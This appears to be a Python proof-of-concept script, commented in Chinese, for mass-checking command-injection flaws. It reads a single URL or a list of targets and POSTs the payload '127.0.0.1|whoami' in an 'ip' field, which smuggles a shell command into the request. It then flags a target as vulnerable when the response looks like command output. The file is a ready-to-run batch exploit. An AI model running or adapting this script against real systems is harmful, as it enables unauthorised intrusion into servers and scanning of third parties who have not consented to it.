import requests
import argparse

# ================== 文件读取 ==================
def readfile(file):
    lines = []
    with open(file, "r", encoding="utf-8") as f:
        for line in f:
            line = line.strip()
            if line:
                lines.append(line)
    return lines

# ================== 命令行参数 ==================
parser = argparse.ArgumentParser(description="POST 命令执行 RCE POC")
parser.add_argument("-u", "--url", help="单个漏洞地址")
parser.add_argument("-t", "--txt", help="批量漏洞地址文件")
args = parser.parse_args()

# ================== 目标列表 ==================
targets = []
if args.url:
    targets.append(args.url)
elif args.txt:
    targets = readfile(args.txt)
else:
    print("[-] 请使用 -u 或 -t")
    exit()

# ================== 命令执行数据 ==================
data = {
    "ip": "127.0.0.1|whoami"
}

# ================== 批量检测 ==================
print("[*] 开始批量检测命令执行漏洞...\n")

for url in targets:
    try:
        
        res = requests.post(url=url, data=data, timeout=3)
        
        # 判断是否执行成功（看有没有用户/root/系统信息）
        if "root" in res.text or "admin" in res.text or "Users" in res.text:
            print(f"[✅ 存在漏洞] {url}")
            print(f"执行结果：{res.text[:50]}...")
        else:
            print(f"[❌ 无漏洞] {url}")
    except:
        print(f"[❌ 访问失败] {url}")

print("\n[*] 检测完成！")